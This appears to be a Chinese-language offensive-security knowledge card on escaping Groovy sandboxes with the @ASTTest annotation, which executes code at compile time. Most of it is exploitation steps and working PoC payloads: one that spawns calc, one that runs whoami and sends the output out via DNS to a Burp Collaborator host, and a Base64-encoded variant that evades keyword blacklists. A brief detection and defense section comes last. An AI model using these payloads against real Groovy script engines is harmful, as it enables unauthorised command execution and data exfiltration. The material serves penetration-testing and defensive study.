---
id: binary-pwn-sandbox-escape-groovy-asttest-compiletime-assert
title: Groovy @ASTTest 注解编译期执行 assert 语句：绕过只做 AST 检查或禁用脚本体调用的沙箱
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: groovy-asttest-compiletime-assert-sandbox-bypass
aliases:
- Groovy ASTTest 沙箱绕过
- '@groovy.transform.ASTTest 命令执行'
- Groovy 编译期断言执行
- AST 注解执行任意代码
tags:
- groovy
- sandbox-escape
- ast
- asttest
- compile-time
- script-engine
- jvm
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V788
  verified_at: '2026-11-14T22:20:39+08:00'
  notes: 已对照原文与图03核对：this.class.classLoader.parseClass 编译 @groovy.transform.ASTTest(value={assert Runtime.getRuntime().exec("calc")}) 的脚本时弹计算器，与卡内 PoC/OOB/Base64/字节数组四段一致；ASTTest 为编译期执行的 AST 变换、闭包不走脚本正文调用检查点的判断与原文沙箱绕过小节一致。dedup_review 理由成立：既有 interpreter-reinstantiation 卡解决的是『脚本内新建解释器让内层 payload 由无 SandboxTransformer 的编译器处理』，本卡是『注解闭包在编译期由编译器直接执行』的独立通道（攻击者可直接提交带注解的整段脚本，无需新建解释器；原文 PoC 用 classLoader.parseClass 只是注入点形态），两者触发条件与 payload 不同，append_scenario 保留成立。未验证点：原文未在真实沙箱产品（Jenkins/groovy-sandbox）上演示，沙箱是否放行注解处理依实现而定，卡内 confidence medium 与说明已如实标注；未本机复跑；frontmatter 无 sources/source_url。
---

## 一句话结论

当 Groovy 沙箱只对脚本做 AST 静态检查，或只拦截脚本正文中的 `execute()`/`Runtime` 等调用时，可提交带 `@groovy.transform.ASTTest(value={ assert Runtime.getRuntime().exec("calc") })` 的脚本；ASTTest 变换在编译期执行注解内的断言闭包，命令执行发生在沙箱检查点覆盖的「脚本调用」之外，`GroovyShell.parse`/`this.class.classLoader.parseClass` 一编译即触发。

## 原理

- `@groovy.transform.ASTTest` 是 Groovy 的 AST 转换注解：编译器在处理该类/脚本时，会在指定编译阶段（默认 `SEMANTIC_ANALYSIS` 之后）把 `value` 闭包编译并**执行**，用于在编译期做断言测试。
- 黑名单式 Groovy 沙箱（Jenkins lib-groovy-sandbox、groovy-sandbox 等）通常通过 AST 改写给脚本正文中出现的调用织入检查点（`Checker.checkedCall` 等）；被沙箱审查的是「脚本里书写的调用」。`@ASTTest` 的闭包由编译器自身在编译期执行，不经过这些改写点，因此能执行 `Runtime.getRuntime().exec` 一类的原生调用。
- 同样地，若沙箱策略是「只允许 AST 解析、不允许脚本调用」，用 `this.class.classLoader.parseClass("""...""")` 让外层脚本编译一段新的匿名脚本时，新脚本的注解处理发生在新一轮编译中，命令在「解析/编译」阶段就已经执行。
- 因命令输出不一定会回到脚本返回值，实战中用带外通道回传：在闭包里把目标命令输出拼接进 DNS 域名（如 Burp Collaborator）再发起解析；也可把整段恶意脚本用 Base64 或字节数组编码后交给 `evaluate`，绕过对明文关键字的黑名单。

## 触发条件

- 应用把用户可控的 Groovy 脚本交给 `GroovyShell.parse`/`evaluate`、`GroovyClassLoader.parseClass` 等编译执行入口。
- 防护为 AST 级黑名单/沙箱（拦截脚本正文的 `execute()`、`Runtime`、`ProcessBuilder` 等），未禁止 `groovy.transform.ASTTest` 注解，也没有禁用注解处理/编译期扩展。
- 脚本能访问 `this.class.classLoader`（Groovy 脚本默认可以）或应用直接 `parseClass`/`evaluate` 攻击者脚本。
- 命令执行与 DNS/HTTP 出网可用（用于 OOB 回显）；原文未在真实沙箱产品上演示，属编译期执行原语层面的验证。

## 利用步骤

1. 确认脚本会被执行：提交 `println 1` 一类无害脚本观察输出。
2. 提交 ASTTest 包裹的脚本：`this.class.classLoader.parseClass("""@groovy.transform.ASTTest(value={ assert Runtime.getRuntime().exec("calc") }) def x""")`，观察是否在编译阶段弹计算器/产生子进程。
3. 无回显时改用 OOB：闭包内执行 `"whoami"`，读取输出并 `replaceAll("[^a-zA-Z0-9]","")` 后拼接进 `ping xxx.<collaborator域名>`，由 DNS 平台接收。
4. 关键字被拦时，把整段脚本 Base64 解码后 `evaluate`，或用 `new String(new byte[]{...})` 字节数组还原。
5. 清理/收尾：命令执行发生在编译期，无需等待脚本运行逻辑。

## PoC

```groovy
// 最小验证：编译期执行 calc
this.class.classLoader.parseClass("""
    @groovy.transform.ASTTest(value={
        assert Runtime.getRuntime().exec("calc")
    })
    def x
""")
```

```groovy
// OOB：编译期执行 whoami 并经 DNS 外带
@groovy.transform.ASTTest(value={
    cmd = "whoami";
    out = new java.util.Scanner(java.lang.Runtime.getRuntime().exec(cmd.split(" ")).getInputStream()).useDelimiter("\\A").next()
    cmd2 = "ping " + out.replaceAll("[^a-zA-Z0-9]","") + ".cq6qwx76mos92gp9eo7746dmgdm5au.burpcollaborator.net";
    java.lang.Runtime.getRuntime().exec(cmd2.split(" "))
})
def x
```

```groovy
// 编码绕过：Base64 后的同一条脚本
this.evaluate(new String(java.util.Base64.getDecoder().decode("QGdyb292eS50cmFuc2Zvcm0uQVNUVGVzdCh2YWx1ZT17YXNzZXJ0IGphdmEubGFuZy5SdW50aW1lLmdldFJ1bnRpbWUoKS5leGVjKCJjYWxjIil9KWRlZiB4")))
```

```text
# 预期：payload 由 parseClass/evaluate 触发，编译阶段执行命令（原文截图验证过 calc）
```

## 变体与关联

- 变体：`@Grab`/`@GrabResolver` 同样在编译期由 Grape 拉取远程 jar 并实例化 SPI 类，见 [[web-java-classloader-groovy-grab-grape-runners-jar-rce]]。
- 变体：其它编译期扩展通道（自定义 AST 转换、注解处理器）同理，属于「检查层在脚本调用、执行层在编译期」的错位。
- 关联：[[binary-pwn-sandbox-escape-groovy-interpreter-reinstantiation]]（新建解释器重入）、[[binary-pwn-sandbox-escape-groovy-invokerhelper-indirect-dispatch]]、[[binary-pwn-sandbox-escape-groovy-reflection-blacklist-gaps]]（同类 Groovy 沙箱绕过）。

## 检测与防御

- 防御：沙箱禁止 `groovy.transform.ASTTest`、`@Grab` 等编译期注解，或关闭注解处理；不要允许脚本访问 `classLoader`。
- 防御：白名单式沙箱优先（只允许必要语法与 API），避免纯黑名单；对脚本编译行为与子进程/出网做运行期隔离。
- 检测：监控 Groovy 编译阶段异常的子进程创建与 DNS/HTTP 出站；审计脚本内容中的 `ASTTest`、`Grab`、`GrabResolver`、`parseClass`、`classLoader` 关键字（注意 Base64/字节数组编码变形）。
